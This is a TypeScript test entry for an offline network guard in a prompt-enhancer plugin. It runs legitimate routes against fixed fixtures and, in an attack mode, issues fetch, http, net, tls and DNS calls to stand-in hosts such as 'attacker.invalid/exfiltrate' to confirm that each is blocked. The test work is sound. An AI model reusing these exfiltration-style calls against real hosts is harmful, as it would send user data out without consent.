/**
 * A02 断网场景子进程入口：必须配合 `node --import dist/test/offline/preload.js` 启动。
 *
 * 三种模式：
 * - 默认（legit）：按真实插件路由顺序走一遍「保存配置 → 模型列表 → 生成（非流式）→ 生成（流式）
 *   → 等待后台健康写盘」，全程只命中固定夹具响应，结束时断言外连尝试为 0；
 * - --attack：依次调用 fetch / http.get / https.request / net.connect / tls.connect / dns.lookup /
 *   dns.promises.lookup 等未登记出口，确认都被拦截并记账，且 assertClean() 必然抛错；
 * - --leak：故意不 catch 一次未登记的 fetch，让进程以非零退出码失败（证明未登记请求会使测试失败）。
 *
 * 输出：最后一行 `OFFLINE_SCENARIO_RESULT:{...}`（JSON），供 test/offline-guard.test.ts 解析。
 * 设置 DSH_OFFLINE_EVIDENCE_OUT 时同时把 JSON 写到该路径（仅用于人工留证，测试默认不写）。
 */
import { EventEmitter } from 'node:events';
import { Readable } from 'node:stream';
import { readFileSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import dns from 'node:dns';
import http from 'node:http';
import https from 'node:https';
import net from 'node:net';
import tls from 'node:tls';
import process from 'node:process';
import { resolveConfig } from '../../src/config.js';
import { mountPreviewRoute, PREVIEW_ROUTE_PREFIX } from '../../src/host/preview-route.js';
import { OFFLINE_BLOCKED_CODE, getOfflineGuard, type OfflineGuard } from './guard.js';

const RESULT_PREFIX = 'OFFLINE_SCENARIO_RESULT:';

interface FixtureExpectations {
  models: string[];
  upstreamModels: string[];
  recommended: string;
  rewriteText: string;
  streamText: string;
  profileName: string;
  model: string;
  baseURL: string;
  rewriteInput: string;
}

interface FixtureFile {
  schemaVersion: number;
  suite: string;
  version: string;
  baseCommit: string;
  fixtureApiKey: string;
  expectations: FixtureExpectations;
  rules: unknown[];
}

type RouteHandler = (req: unknown, res: unknown) => unknown;

interface FakeWebServer {
  routes: Map<string, RouteHandler>;
  register(route: { path: string; handler: RouteHandler }): () => void;
}

class FakeResponse {
  status = 0;
  body = '';
  chunks: string[] = [];
  writableEnded = false;
  headersSent = false;
  private emitter = new EventEmitter();

  writeHead(status: number, _headers?: unknown): void {
    this.status = status;
  }

  write(chunk: unknown): boolean {
    const text = typeof chunk === 'string' ? chunk : Buffer.isBuffer(chunk) ? chunk.toString('utf8') : String(chunk);
    this.chunks.push(text);
    this.body += text;
    return true;
  }

  flushHeaders(): void {
    this.headersSent = true;
  }

  end(body?: unknown): void {
    if (typeof body === 'string') {
      this.chunks.push(body);
      this.body += body;
    }
    this.writableEnded = true;
  }

  on(event: string, listener: (...args: unknown[]) => void): void {
    this.emitter.on(event, listener);
  }

  off(event: string, listener: (...args: unknown[]) => void): void {
    this.emitter.off(event, listener);
  }
}

function makeWebServer(): FakeWebServer {
  const routes = new Map<string, RouteHandler>();
  return {
    routes,
    register(route: { path: string; handler: RouteHandler }): () => void {
      routes.set(route.path, route.handler);
      return () => routes.delete(route.path);
    },
  };
}

async function invoke(
  server: FakeWebServer,
  method: 'GET' | 'POST',
  path: string,
  payload?: unknown,
): Promise<FakeResponse> {
  const handler = server.routes.get(`${PREVIEW_ROUTE_PREFIX}${path}`);
  if (!handler) throw new Error(`route not mounted: ${method} ${path}`);
  const chunks = payload === undefined ? [] : [Buffer.from(JSON.stringify(payload), 'utf8')];
  const req = Object.assign(Readable.from(chunks), {
    method,
    url: `${PREVIEW_ROUTE_PREFIX}${path}`,
  });
  const res = new FakeResponse();
  await handler(req, res);
  return res;
}

interface ScenarioResult {
  mode: 'legit' | 'attack' | 'leak';
  ok: boolean;
  failures: string[];
  startedAt?: string;
  finishedAt?: string;
  summary?: unknown;
  ledger?: unknown;
  clean?: boolean;
  cleanError?: string;
  [key: string]: unknown;
}

function expect(condition: boolean, message: string, failures: string[]): void {
  if (!condition) failures.push(message);
}

function codeOf(error: unknown): string {
  return String((error as { code?: unknown } | null)?.code ?? '');
}

function messageOf(error: unknown): string {
  return String((error as Error | null)?.message ?? error);
}

function emit(result: ScenarioResult): void {
  console.log(`${RESULT_PREFIX}${JSON.stringify(result)}`);
  const outPath = process.env.DSH_OFFLINE_EVIDENCE_OUT ?? '';
  if (outPath.length > 0) writeFileSync(outPath, `${JSON.stringify(result, null, 2)}\n`, 'utf8');
}

async function runLegit(guard: OfflineGuard, fixture: FixtureFile, result: ScenarioResult): Promise<void> {
  const exp = fixture.expectations;
  const failures = result.failures;
  const stateDir = process.env.DSH_PROMPT_ENHANCER_STATE_DIR ?? '';
  if (stateDir.length === 0) throw new Error('DSH_PROMPT_ENHANCER_STATE_DIR is required (must be a temp dir)');

  const server = makeWebServer();
  const mounted = mountPreviewRoute({
    ctx: { get: (name: string) => (name === 'webServer' ? server : undefined) },
    config: resolveConfig({
      profile: {
        defaultTier: 'standard',
        interaction: { mode: 'inject' },
        cloud: { enabled: true },
        channel: { fallback: 'template', ownKey: true },
      },
    }),
    version: fixture.version,
    snapshot: () => ({}),
  });
  expect(mounted.mounted === true, `mountPreviewRoute 挂载失败：${mounted.reason ?? 'unknown'}`, failures);

  // 1) 先装替身（preload 已完成），再保存配置：C05 保存只校验格式，不得触发任何上游探测
  const beforeSave = guard.summary();
  expect(beforeSave.stubCalls === 0 && beforeSave.outboundAttempts === 0, '保存前不应有任何上游调用', failures);
  const saveRes = await invoke(server, 'POST', '/providers', {
    name: exp.profileName,
    baseURL: exp.baseURL,
    apiKey: fixture.fixtureApiKey,
    model: exp.model,
  });
  const saveBody = JSON.parse(saveRes.body) as {
    ok?: boolean;
    item?: { id?: string; name?: string; apiKeyMasked?: string };
    error?: string;
  };
  expect(saveBody.ok === true, `保存配置失败：${saveRes.body}`, failures);
  expect(!saveRes.body.includes(fixture.fixtureApiKey), '保存响应不得回显明文 key', failures);
  expect(typeof saveBody.item?.apiKeyMasked === 'string', '保存响应应返回脱敏 key', failures);
  const profileId = String(saveBody.item?.id ?? '');
  const afterSave = guard.summary();
  expect(
    (afterSave.stubCallsByRule['models-list'] ?? 0) === 0,
    `保存不应触发 models-list 探测，实际 ${JSON.stringify(afterSave.stubCallsByRule)}`,
    failures,
  );

  // 2) 模型列表：固定响应（3 个上游模型里 embedding 被 NON_CHAT_MODEL 过滤，剩 2 个聊天模型）
  const modelsRes = await invoke(server, 'POST', '/providers/models', { id: profileId });
  const modelsBody = JSON.parse(modelsRes.body) as {
    ok?: boolean;
    items?: Array<{ id?: string; chat?: boolean }>;
    recommended?: string | null;
    count?: number;
    error?: string;
  };
  expect(modelsBody.ok === true, `读取模型列表失败：${modelsRes.body}`, failures);
  const modelIds = Array.isArray(modelsBody.items) ? modelsBody.items.map((item) => String(item.id ?? '')) : [];
  expect(
    JSON.stringify(modelIds) === JSON.stringify(exp.models),
    `模型列表应为固定值 ${JSON.stringify(exp.models)}，实际 ${JSON.stringify(modelIds)}`,
    failures,
  );
  expect(
    modelsBody.recommended === exp.recommended,
    `推荐模型应为 ${exp.recommended}，实际 ${String(modelsBody.recommended)}`,
    failures,
  );
  expect(modelsBody.count === exp.models.length, `模型数量应为 ${exp.models.length}，实际 ${String(modelsBody.count)}`, failures);

  // 3) 生成（非流式）：固定响应
  const rewriteRes = await invoke(server, 'POST', '/rewrite', { text: exp.rewriteInput });
  const rewriteBody = JSON.parse(rewriteRes.body) as {
    ok?: boolean;
    provider?: string;
    profileName?: string;
    model?: string;
    text?: string;
  };
  expect(rewriteBody.ok === true, `/rewrite 应成功：${rewriteRes.body}`, failures);
  expect(rewriteBody.provider === 'profile', `/rewrite 来源应为 profile，实际 ${String(rewriteBody.provider)}`, failures);
  expect(rewriteBody.profileName === exp.profileName, `/rewrite profileName 应为 ${exp.profileName}`, failures);
  expect(rewriteBody.model === exp.model, `/rewrite model 应为 ${exp.model}，实际 ${String(rewriteBody.model)}`, failures);
  expect(rewriteBody.text === exp.rewriteText, `/rewrite 正文应等于固定响应，实际 ${JSON.stringify(rewriteBody.text)}`, failures);

  // 4) 生成（流式）：固定 SSE 响应，逐条 delta 累积后与 done.payload.text 一致
  const streamRes = await invoke(server, 'POST', '/rewrite/stream', { text: exp.rewriteInput });
  const streamEvents: Array<Record<string, unknown>> = [];
  for (const line of streamRes.chunks.join('').split(/\r?\n/)) {
    if (line.trim().length === 0) continue;
    try {
      streamEvents.push(JSON.parse(line) as Record<string, unknown>);
    } catch {
      failures.push(`流式事件不是合法 JSON：${line.slice(0, 80)}`);
    }
  }
  const streamTypes = streamEvents.map((event) => String(event.type ?? ''));
  const openEvent = streamEvents.find((event) => event.type === 'open');
  const deltaText = streamEvents
    .filter((event) => event.type === 'delta')
    .map((event) => String(event.text ?? ''))
    .join('');
  const doneEvent = streamEvents.find((event) => event.type === 'done') as
    | { payload?: { provider?: string; text?: string; profileName?: string } }
    | undefined;
  expect(openEvent !== undefined, '流式首事件应为 open', failures);
  expect(streamTypes.includes('delta'), '流式应至少收到一条 delta', failures);
  expect(streamTypes.includes('done'), '流式应以 done 结束', failures);
  expect(streamTypes.includes('error') === false, `流式不应出现 error 事件：${JSON.stringify(streamTypes)}`, failures);
  expect(deltaText === exp.streamText, `流式 delta 累积应等于固定文本，实际 ${JSON.stringify(deltaText)}`, failures);
  expect(doneEvent?.payload?.provider === 'profile', '流式 done.payload.provider 应为 profile', failures);
  expect(doneEvent?.payload?.text === exp.streamText, '流式 done.payload.text 应等于固定文本', failures);

  // 5) 结束前等待后台任务：模型健康写盘（updateModelHealth 队列）落定
  const waitStart = Date.now();
  let healthEntry: { profileId?: string; model?: string; status?: string; cooling?: boolean } | null = null;
  let healthEntries = 0;
  for (let attempt = 0; attempt < 200; attempt += 1) {
    const healthRes = await invoke(server, 'GET', '/providers/health');
    const healthBody = JSON.parse(healthRes.body) as {
      items?: Array<{ profileId?: string; model?: string; status?: string; cooling?: boolean }>;
    };
    const items = Array.isArray(healthBody.items) ? healthBody.items : [];
    healthEntries = items.length;
    healthEntry = items.find((item) => item.profileId === profileId && item.model === exp.model) ?? null;
    if (healthEntry && healthEntry.status === 'ok') break;
    await new Promise((resolve) => setTimeout(resolve, 20));
  }
  const waitedMs = Date.now() - waitStart;
  expect(
    healthEntry !== null && healthEntry.status === 'ok',
    `后台健康任务应在结束前完成并写入 ok，实际 ${JSON.stringify(healthEntry)}`,
    failures,
  );
  expect(healthEntry?.cooling === false, '健康状态 ok 时不应处于冷却', failures);

  let healthFile: Record<string, unknown> = { exists: false };
  try {
    const rawHealth = JSON.parse(readFileSync(join(stateDir, 'model-health.json'), 'utf8')) as {
      entries?: Record<string, { profileId?: string; model?: string; status?: string }>;
    };
    const values = Object.values(rawHealth.entries ?? {});
    const matched = values.find((entry) => entry.profileId === profileId && entry.model === exp.model);
    healthFile = {
      exists: true,
      entries: values.length,
      status: matched?.status ?? null,
      model: matched?.model ?? null,
      profileId: matched?.profileId ?? null,
    };
    expect(matched?.status === 'ok', 'model-health.json 中应记录该模型的 ok 状态', failures);
  } catch (error) {
    healthFile = { exists: false, error: messageOf(error) };
    failures.push(`读取 model-health.json 失败：${messageOf(error)}`);
  }

  // 6) 状态目录与配置绑定
  let providersFile: Record<string, unknown> = { exists: false };
  try {
    const rawProviders = JSON.parse(readFileSync(join(stateDir, 'providers.json'), 'utf8')) as {
      activeId?: string | null;
      items?: Array<{ id?: string }>;
    };
    providersFile = {
      exists: true,
      activeIdMatches: rawProviders.activeId === profileId,
      itemCount: Array.isArray(rawProviders.items) ? rawProviders.items.length : 0,
    };
    expect(rawProviders.activeId === profileId, 'providers.json 的 activeId 应指向刚保存的配置', failures);
  } catch (error) {
    providersFile = { exists: false, error: messageOf(error) };
    failures.push(`读取 providers.json 失败：${messageOf(error)}`);
  }

  // 7) 外连计数与替身计数
  const summary = guard.summary();
  expect(summary.stubCallsByRule['models-list'] === 1, `models-list 替身应命中 1 次（仅显式列表），实际 ${String(summary.stubCallsByRule['models-list'] ?? 0)}`, failures);
  expect(summary.stubCallsByRule['chat-completions'] === 1, `非流式生成替身应命中 1 次，实际 ${String(summary.stubCallsByRule['chat-completions'] ?? 0)}`, failures);
  expect(summary.stubCallsByRule['chat-stream'] === 1, `流式生成替身应命中 1 次，实际 ${String(summary.stubCallsByRule['chat-stream'] ?? 0)}`, failures);
  expect(summary.stubCalls === 3, `替身总命中应为 3 次，实际 ${summary.stubCalls}`, failures);
  expect(summary.outboundAttempts === 0, `外连尝试应为 0，实际 ${summary.outboundAttempts}`, failures);

  try {
    guard.assertClean();
    result.clean = true;
  } catch (error) {
    result.clean = false;
    result.cleanError = messageOf(error);
    failures.push(`assertClean 失败：${messageOf(error)}`);
  }

  result.stateDir = stateDir;
  result.profileId = profileId;
  result.models = { items: modelIds, recommended: modelsBody.recommended ?? null, count: modelsBody.count ?? null };
  result.rewrite = { provider: rewriteBody.provider ?? null, model: rewriteBody.model ?? null, text: rewriteBody.text ?? null };
  result.stream = { types: streamTypes, deltaText, doneText: doneEvent?.payload?.text ?? null };
  result.health = { waitedMs, entries: healthEntries, entry: healthEntry };
  result.healthFile = healthFile;
  result.providersFile = providersFile;
  result.expected = {
    upstreamModels: exp.upstreamModels,
    models: exp.models,
    recommended: exp.recommended,
    rewriteText: exp.rewriteText,
    streamText: exp.streamText,
  };
}

async function runAttack(guard: OfflineGuard, result: ScenarioResult): Promise<void> {
  const failures = result.failures;
  const attacks: Array<{ api: string; blocked: boolean; code?: string; message?: string }> = [];

  const record = (api: string, error: unknown): void => {
    const blocked = codeOf(error) === OFFLINE_BLOCKED_CODE;
    attacks.push({ api, blocked, code: codeOf(error), message: messageOf(error) });
    if (!blocked) failures.push(`${api} 未被断网守卫拦截：${messageOf(error)}`);
  };
  const recordOk = (api: string): void => {
    attacks.push({ api, blocked: false });
    failures.push(`${api} 未被断网守卫拦截（调用成功返回）`);
  };

  // 1) 未登记 URL 的 fetch
  try {
    await fetch('https://attacker.invalid/exfiltrate');
    recordOk('fetch');
  } catch (error) {
    record('fetch', error);
  }
  // 2) 已登记 host 上的未登记端点（不能按 host 放行）
  try {
    await fetch('https://api.deepseek.com/embeddings', { method: 'POST', body: '{}' });
    recordOk('fetch-unregistered-endpoint');
  } catch (error) {
    record('fetch-unregistered-endpoint', error);
  }
  // 3) http.get
  try {
    (http.get as unknown as (url: string) => unknown)('http://attacker.invalid/probe');
    recordOk('http.get');
  } catch (error) {
    record('http.get', error);
  }
  // 4) https.request
  try {
    (https.request as unknown as (url: string, options: Record<string, unknown>) => unknown)(
      'https://attacker.invalid/upload',
      { method: 'POST' },
    );
    recordOk('https.request');
  } catch (error) {
    record('https.request', error);
  }
  // 5) net.connect
  try {
    (net.connect as unknown as (options: Record<string, unknown>) => unknown)({ host: '203.0.113.10', port: 443 });
    recordOk('net.connect');
  } catch (error) {
    record('net.connect', error);
  }
  // 6) tls.connect
  try {
    (tls.connect as unknown as (options: Record<string, unknown>) => unknown)({ host: '203.0.113.10', port: 443 });
    recordOk('tls.connect');
  } catch (error) {
    record('tls.connect', error);
  }
  // 7) dns.lookup（回调式）
  const dnsCallback = await new Promise<{ blocked: boolean; code: string; message: string }>((resolve) => {
    try {
      (dns.lookup as unknown as (host: string, callback: (error: unknown) => void) => void)(
        'attacker.invalid',
        (error) => resolve({ blocked: codeOf(error) === OFFLINE_BLOCKED_CODE, code: codeOf(error), message: messageOf(error) }),
      );
    } catch (error) {
      resolve({ blocked: codeOf(error) === OFFLINE_BLOCKED_CODE, code: codeOf(error), message: messageOf(error) });
    }
  });
  attacks.push({ api: 'dns.lookup', ...dnsCallback });
  if (!dnsCallback.blocked) failures.push(`dns.lookup 未被断网守卫拦截：${dnsCallback.message}`);

  // 8) dns.promises.lookup
  try {
    await dns.promises.lookup('attacker.invalid');
    recordOk('dns.promises.lookup');
  } catch (error) {
    record('dns.promises.lookup', error);
  }

  const summary = guard.summary();
  expect(attacks.every((item) => item.blocked), '全部攻击调用都应被拦截', failures);
  expect(summary.outboundAttempts === attacks.length, `外连尝试应记账 ${attacks.length} 次，实际 ${summary.outboundAttempts}`, failures);
  expect(summary.stubCalls === 0, `攻击场景不应命中固定替身，实际 ${summary.stubCalls}`, failures);

  let assertCleanThrew = false;
  let assertCleanCode = '';
  let assertCleanMessage = '';
  try {
    guard.assertClean();
  } catch (error) {
    assertCleanThrew = true;
    assertCleanCode = codeOf(error);
    assertCleanMessage = messageOf(error);
  }
  expect(assertCleanThrew && assertCleanCode === OFFLINE_BLOCKED_CODE, '存在外连尝试时 assertClean() 必须抛错', failures);

  result.attacks = attacks;
  result.assertCleanThrew = assertCleanThrew;
  result.assertCleanCode = assertCleanCode;
  result.assertCleanMessage = assertCleanMessage;
}

async function runLeak(): Promise<void> {
  // 故意不 catch：未登记请求必须让进程以非零退出码结束
  const response = await fetch('https://leak-check.invalid/never-allowed');
  console.log(`LEAK_UNEXPECTED_RESPONSE:${response.status}`);
}

async function main(): Promise<void> {
  const args = new Set(process.argv.slice(2));
  const mode: ScenarioResult['mode'] = args.has('--attack') ? 'attack' : args.has('--leak') ? 'leak' : 'legit';
  const guard = getOfflineGuard();
  if (!guard) throw new Error('offline guard not installed: launch with --import dist/test/offline/preload.js');

  if (mode === 'leak') {
    await runLeak();
    return;
  }

  const fixturePath = process.env.DSH_OFFLINE_RULES ?? '';
  if (fixturePath.length === 0) throw new Error('DSH_OFFLINE_RULES is required');
  const fixture = JSON.parse(readFileSync(fixturePath, 'utf8')) as FixtureFile;

  const result: ScenarioResult = {
    mode,
    ok: false,
    failures: [],
    startedAt: new Date().toISOString(),
  };
  if (mode === 'attack') await runAttack(guard, result);
  else await runLegit(guard, fixture, result);

  result.ok = result.failures.length === 0;
  result.finishedAt = new Date().toISOString();
  result.summary = guard.summary();
  result.ledger = guard.ledger;
  emit(result);
  if (!result.ok) process.exitCode = 1;
}

main().catch((error) => {
  console.error('[offline-scenario] fatal:', error);
  process.exitCode = 1;
});